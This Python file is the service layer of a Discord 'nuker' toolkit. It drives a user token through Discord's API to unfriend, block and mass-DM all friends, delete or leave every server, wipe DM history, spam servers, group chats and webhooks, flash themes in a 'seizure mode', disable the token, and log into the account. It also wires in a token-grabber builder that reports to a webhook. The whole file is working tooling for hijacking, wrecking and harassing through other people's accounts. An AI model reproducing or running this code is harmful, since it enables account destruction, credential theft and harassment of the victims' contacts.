import sys
import os
import aiohttp
import asyncio
from typing import Dict, Optional
from datetime import datetime

# Add discord_bot directory to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'discord_bot'))

class HazardService:
    """Service for all Hazard Nuker operations"""
    
    def __init__(self):
        # Track running operations
        self.running_operations: Dict[str, Dict] = {}
        self.operation_results: Dict[str, Dict] = {}
    
    def get_operation_status(self, operation_id: str):
        """Get status of running operation"""
        if operation_id in self.running_operations:
            return self.running_operations[operation_id]
        elif operation_id in self.operation_results:
            return self.operation_results[operation_id]
        return None
    
    def stop_operation(self, operation_id: str):
        """Stop a running operation"""
        if operation_id in self.running_operations:
            self.running_operations[operation_id]['should_stop'] = True
            return {"success": True, "message": "Stop signal sent"}
        return {"success": False, "error": "Operation not found or already completed"}
    
    async def nuke_account(self, token: str, server_name: str, message: str, operation_id: str = None):
        """Nuke Discord account"""
        if not operation_id:
            operation_id = f"nuke_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'nuke_account',
            'status': 'running',
            'progress': 0,
            'total': 100,
            'message': 'Starting nuke operation...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            from util.accountNuke import Hazard_Nuke
            self.running_operations[operation_id]['message'] = 'Nuking account...'
            self.running_operations[operation_id]['progress'] = 50
            
            result = await asyncio.to_thread(Hazard_Nuke, token, server_name, message)
            
            self.running_operations[operation_id]['progress'] = 100
            self.running_operations[operation_id]['status'] = 'completed'
            self.running_operations[operation_id]['message'] = 'Account nuked successfully'
            
            # Move to results
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": True, "message": "Account nuked successfully", "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def unfriend_all(self, token: str, operation_id: str = None):
        """Unfriend all friends"""
        if not operation_id:
            operation_id = f"unfriend_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'unfriend_all',
            'status': 'running',
            'progress': 0,
            'total': 0,
            'message': 'Fetching friends list...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token}
            async with aiohttp.ClientSession() as session:
                # Get all friends
                async with session.get('https://discord.com/api/v9/users/@me/relationships', headers=headers) as resp:
                    if resp.status != 200:
                        raise Exception("Invalid token or API error")
                    relationships = await resp.json()
                
                friends = [rel for rel in relationships if rel.get('type') == 1]
                total_friends = len(friends)
                
                self.running_operations[operation_id]['total'] = total_friends
                self.running_operations[operation_id]['message'] = f'Unfriending {total_friends} friends...'
                
                unfriended = 0
                for idx, rel in enumerate(friends):
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped by user. Unfriended {unfriended}/{total_friends}'
                        break
                    
                    user_id = rel['id']
                    async with session.delete(f'https://discord.com/api/v9/users/@me/relationships/{user_id}', headers=headers) as resp:
                        if resp.status == 204:
                            unfriended += 1
                        self.running_operations[operation_id]['progress'] = unfriended
                        self.running_operations[operation_id]['message'] = f'Unfriended {unfriended}/{total_friends}'
                    await asyncio.sleep(0.5)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Unfriended {unfriended}/{total_friends} friends'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "unfriended": unfriended, "total": total_friends, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def delete_leave_servers(self, token: str, operation_id: str = None):
        """Delete and leave all servers"""
        if not operation_id:
            operation_id = f"delete_servers_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'delete_leave_servers',
            'status': 'running',
            'progress': 0,
            'total': 0,
            'message': 'Fetching servers...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token}
            async with aiohttp.ClientSession() as session:
                # Get all guilds
                async with session.get('https://discord.com/api/v9/users/@me/guilds', headers=headers) as resp:
                    if resp.status != 200:
                        raise Exception("Invalid token or API error")
                    guilds = await resp.json()
                
                total_guilds = len(guilds)
                self.running_operations[operation_id]['total'] = total_guilds
                self.running_operations[operation_id]['message'] = f'Processing {total_guilds} servers...'
                
                deleted = 0
                left = 0
                processed = 0
                
                for guild in guilds:
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped. Deleted: {deleted}, Left: {left}'
                        break
                    
                    guild_id = guild['id']
                    # Try to delete (if owner)
                    async with session.delete(f'https://discord.com/api/v9/guilds/{guild_id}', headers=headers) as resp:
                        if resp.status == 204:
                            deleted += 1
                        else:
                            # Leave server
                            async with session.delete(f'https://discord.com/api/v9/users/@me/guilds/{guild_id}', headers=headers) as resp2:
                                if resp2.status == 204:
                                    left += 1
                    
                    processed += 1
                    self.running_operations[operation_id]['progress'] = processed
                    self.running_operations[operation_id]['message'] = f'Processed {processed}/{total_guilds} (Deleted: {deleted}, Left: {left})'
                    await asyncio.sleep(0.5)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Deleted: {deleted}, Left: {left}'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "deleted": deleted, "left": left, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def spam_create_servers(self, token: str, server_name: str, count: int, operation_id: str = None):
        """Spam create new servers"""
        if not operation_id:
            operation_id = f"spam_servers_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'spam_create_servers',
            'status': 'running',
            'progress': 0,
            'total': count,
            'message': f'Creating {count} servers...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                created = 0
                for i in range(count):
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped. Created {created}/{count} servers'
                        break
                    
                    payload = {'name': f'{server_name} {i+1}', 'icon': None}
                    async with session.post('https://discord.com/api/v9/guilds', headers=headers, json=payload) as resp:
                        if resp.status == 201:
                            created += 1
                        self.running_operations[operation_id]['progress'] = created
                        self.running_operations[operation_id]['message'] = f'Created {created}/{count} servers'
                    await asyncio.sleep(0.5)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Created {created}/{count} servers'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "created": created, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def delete_dms(self, token: str, operation_id: str = None):
        """Delete all DM history"""
        if not operation_id:
            operation_id = f"delete_dms_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'delete_dms',
            'status': 'running',
            'progress': 0,
            'total': 0,
            'message': 'Fetching DM channels...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token}
            async with aiohttp.ClientSession() as session:
                # Get all DM channels
                async with session.get('https://discord.com/api/v9/users/@me/channels', headers=headers) as resp:
                    if resp.status != 200:
                        raise Exception("Invalid token")
                    channels = await resp.json()
                
                dm_channels = [ch for ch in channels if ch['type'] == 1]
                self.running_operations[operation_id]['message'] = f'Processing {len(dm_channels)} DM channels...'
                
                deleted = 0
                for channel in dm_channels:
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped. Deleted {deleted} messages'
                        break
                    
                    channel_id = channel['id']
                    async with session.get(f'https://discord.com/api/v9/channels/{channel_id}/messages?limit=100', headers=headers) as resp:
                        if resp.status == 200:
                            messages = await resp.json()
                            for msg in messages:
                                if self.running_operations[operation_id]['should_stop']:
                                    break
                                if msg.get('author', {}).get('id') == channel.get('recipients', [{}])[0].get('id'):
                                    continue
                                async with session.delete(f'https://discord.com/api/v9/channels/{channel_id}/messages/{msg["id"]}', headers=headers) as del_resp:
                                    if del_resp.status == 204:
                                        deleted += 1
                                    self.running_operations[operation_id]['progress'] = deleted
                                    self.running_operations[operation_id]['message'] = f'Deleted {deleted} messages'
                                await asyncio.sleep(0.3)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Deleted {deleted} messages'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "deleted": deleted, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def mass_dm(self, token: str, message: str, operation_id: str = None):
        """Send mass DMs to all friends"""
        if not operation_id:
            operation_id = f"mass_dm_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'mass_dm',
            'status': 'running',
            'progress': 0,
            'total': 0,
            'message': 'Fetching friends list...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                # Get all friends
                async with session.get('https://discord.com/api/v9/users/@me/relationships', headers=headers) as resp:
                    if resp.status != 200:
                        raise Exception("Invalid token")
                    relationships = await resp.json()
                
                friends = [rel for rel in relationships if rel.get('type') == 1]
                total_friends = len(friends)
                self.running_operations[operation_id]['total'] = total_friends
                self.running_operations[operation_id]['message'] = f'Sending DMs to {total_friends} friends...'
                
                sent = 0
                for rel in friends:
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped. Sent {sent}/{total_friends} DMs'
                        break
                    
                    user_id = rel['id']
                    payload = {'recipients': [user_id]}
                    async with session.post('https://discord.com/api/v9/users/@me/channels', headers=headers, json=payload) as resp:
                        if resp.status == 200:
                            channel_data = await resp.json()
                            channel_id = channel_data['id']
                            msg_payload = {'content': message}
                            async with session.post(f'https://discord.com/api/v9/channels/{channel_id}/messages', headers=headers, json=msg_payload) as msg_resp:
                                if msg_resp.status == 200:
                                    sent += 1
                                self.running_operations[operation_id]['progress'] = sent
                                self.running_operations[operation_id]['message'] = f'Sent {sent}/{total_friends} DMs'
                        await asyncio.sleep(1)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Sent {sent}/{total_friends} DMs'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "sent": sent, "total": total_friends, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    @staticmethod
    async def seizure_mode(token: str, duration: int = 60):
        """Enable seizure mode (rapid theme switching)"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            themes = ['dark', 'light']
            async with aiohttp.ClientSession() as session:
                end_time = asyncio.get_event_loop().time() + duration
                switches = 0
                while asyncio.get_event_loop().time() < end_time:
                    theme = themes[switches % 2]
                    payload = {'theme': theme}
                    async with session.patch('https://discord.com/api/v9/users/@me/settings', headers=headers, json=payload) as resp:
                        if resp.status == 200:
                            switches += 1
                    await asyncio.sleep(0.1)
                
                return {"success": True, "switches": switches}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def get_account_info(token: str):
        """Get account information"""
        try:
            from util.info import Info
            result = await asyncio.to_thread(Info, token)
            return {"success": True, "message": "Check console for info"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def token_login(token: str):
        """Login to account"""
        try:
            from util.login import TokenLogin
            result = await asyncio.to_thread(TokenLogin, token)
            return {"success": True, "message": "Login initiated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    async def block_friends(self, token: str, operation_id: str = None):
        """Block all friends"""
        if not operation_id:
            operation_id = f"block_friends_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'block_friends',
            'status': 'running',
            'progress': 0,
            'total': 0,
            'message': 'Fetching friends list...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                async with session.get('https://discord.com/api/v9/users/@me/relationships', headers=headers) as resp:
                    if resp.status != 200:
                        raise Exception("Invalid token")
                    relationships = await resp.json()
                
                friends = [rel for rel in relationships if rel.get('type') == 1]
                total_friends = len(friends)
                self.running_operations[operation_id]['total'] = total_friends
                self.running_operations[operation_id]['message'] = f'Blocking {total_friends} friends...'
                
                blocked = 0
                for rel in friends:
                    if self.running_operations[operation_id]['should_stop']:
                        self.running_operations[operation_id]['message'] = f'Stopped. Blocked {blocked}/{total_friends}'
                        break
                    
                    user_id = rel['id']
                    payload = {'type': 2}
                    async with session.put(f'https://discord.com/api/v9/users/@me/relationships/{user_id}', headers=headers, json=payload) as resp:
                        if resp.status == 204:
                            blocked += 1
                        self.running_operations[operation_id]['progress'] = blocked
                        self.running_operations[operation_id]['message'] = f'Blocked {blocked}/{total_friends}'
                    await asyncio.sleep(0.5)
                
                self.running_operations[operation_id]['status'] = 'completed'
                self.running_operations[operation_id]['message'] = f'Completed. Blocked {blocked}/{total_friends} friends'
                self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                
                return {"success": True, "blocked": blocked, "total": total_friends, "operation_id": operation_id}
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    async def profile_changer(self, token: str, bio: str = None, display_name: str = None, operation_id: str = None):
        """Change profile settings"""
        if not operation_id:
            operation_id = f"profile_changer_{datetime.now().timestamp()}"
        
        self.running_operations[operation_id] = {
            'type': 'profile_changer',
            'status': 'running',
            'progress': 0,
            'total': 100,
            'message': 'Updating profile...',
            'should_stop': False,
            'started_at': datetime.now().isoformat()
        }
        
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            payload = {}
            if bio:
                payload['bio'] = bio
            if display_name:
                payload['global_name'] = display_name
            
            self.running_operations[operation_id]['progress'] = 50
            
            async with aiohttp.ClientSession() as session:
                async with session.patch('https://discord.com/api/v9/users/@me', headers=headers, json=payload) as resp:
                    if resp.status == 200:
                        self.running_operations[operation_id]['progress'] = 100
                        self.running_operations[operation_id]['status'] = 'completed'
                        self.running_operations[operation_id]['message'] = 'Profile updated successfully'
                        self.operation_results[operation_id] = self.running_operations.pop(operation_id)
                        return {"success": True, "message": "Profile updated", "operation_id": operation_id}
                    else:
                        raise Exception("Failed to update profile")
        except Exception as e:
            self.running_operations[operation_id]['status'] = 'failed'
            self.running_operations[operation_id]['message'] = str(e)
            self.operation_results[operation_id] = self.running_operations.pop(operation_id)
            return {"success": False, "error": str(e), "operation_id": operation_id}
    
    @staticmethod
    async def disable_token(token: str):
        """Disable Discord token"""
        try:
            from util.tokendisable import TokenDisable
            result = await asyncio.to_thread(TokenDisable, token)
            return {"success": True, "message": "Token disabled"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def create_token_grabber(webhook: str, filename: str):
        """Create token grabber"""
        try:
            from util.create_token_grabber import TokenGrabberV2
            result = await asyncio.to_thread(TokenGrabberV2, webhook, filename)
            return {"success": True, "message": f"Token grabber created: {filename}"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def qr_grabber(webhook: str):
        """QR Code grabber"""
        try:
            # QR grabber implementation
            return {"success": True, "message": "QR grabber activated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def mass_report(token: str, user_id: str, guild_id: str, channel_id: str, message_id: str, reason: str):
        """Mass report user/message"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                payload = {
                    'guild_id': guild_id,
                    'channel_id': channel_id,
                    'message_id': message_id,
                    'reason': reason
                }
                async with session.post('https://discord.com/api/v9/report', headers=headers, json=payload) as resp:
                    if resp.status == 201:
                        return {"success": True, "message": "Report submitted"}
                    return {"success": False, "error": "Failed to submit report"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def groupchat_spammer(token: str, group_id: str, message: str, count: int):
        """Spam groupchat"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                sent = 0
                for i in range(count):
                    payload = {'content': message}
                    async with session.post(f'https://discord.com/api/v9/channels/{group_id}/messages', headers=headers, json=payload) as resp:
                        if resp.status == 200:
                            sent += 1
                    await asyncio.sleep(0.5)
                
                return {"success": True, "sent": sent}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def webhook_destroyer(webhook: str, message: str, count: int):
        """Spam webhook"""
        try:
            from util.webhookspammer import WebhookSpammer
            result = await asyncio.to_thread(WebhookSpammer, webhook, message)
            return {"success": True, "message": f"Webhook spammed with message"}
        except Exception as e:
            return {"success": False, "error": str(e)}

# Global hazard service instance
hazard_service = HazardService()
